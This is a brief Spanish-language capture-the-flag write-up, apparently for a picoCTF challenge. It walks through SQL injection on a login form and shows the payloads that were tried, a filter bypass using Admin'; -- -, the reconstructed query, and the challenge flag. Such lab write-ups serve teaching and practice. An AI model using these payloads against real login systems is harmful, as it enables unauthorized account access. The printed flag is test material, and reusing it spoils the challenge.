Aca tenemos otro login, probamos 
```
';
```
Y vemos que cierra bien, si probamos otras cosas vemos que tira 500, por ende podemos inyectar codigo sql
Si probamos la tipica
```
' or 1=1;
```
nos tira error de SQLI Detected

Probamos otras cosas como

```
' LIKE %%; -- -
```
pero tira el mismo error

Por ultimo intentamos algo como
```
Admin'; -- -
```
y obtenemos la flag
```
picoCTF{m0R3_SQL_plz_c34df170}
```


Esto funciona ya que si nos imaginamos como el la query con el payload quedaria
```
SELECT * FROME Users WHERE username = 'Admin'; -- - AND password = '';
```
donde ==Admin'; -- -== es el payload.